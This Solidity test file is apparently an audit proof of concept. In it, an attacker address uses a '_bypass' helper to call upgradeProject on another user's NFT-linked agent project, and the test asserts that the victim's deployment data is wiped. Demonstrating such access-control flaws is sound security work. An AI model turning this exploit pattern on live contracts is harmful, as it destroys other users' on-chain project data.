// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_146_L08_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private victim = address(0xB0B);
    address private attacker = address(0xBAD);
    uint256 private tokenId = 1;
    bytes32 private pid = bytes32(uint256(0x1234));

    function _setupVictimProject() private returns (bytes32) {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, tokenId);

        vm.prank(victim);
        blueprint.createAgentWithNFT(pid, "proposal", address(0), "url", tokenId);
        return pid;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        bytes32 projectId = _setupVictimProject();

        (,, bytes32[] memory beforeIds) = blueprint.getProjectInfo(projectId);
        assertEq(beforeIds.length, 1, "expected deployment id before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (,, bytes32[] memory afterIds) = blueprint.getProjectInfo(projectId);
        assertEq(afterIds.length, 0, "project deployment data was not reset");
    }
}
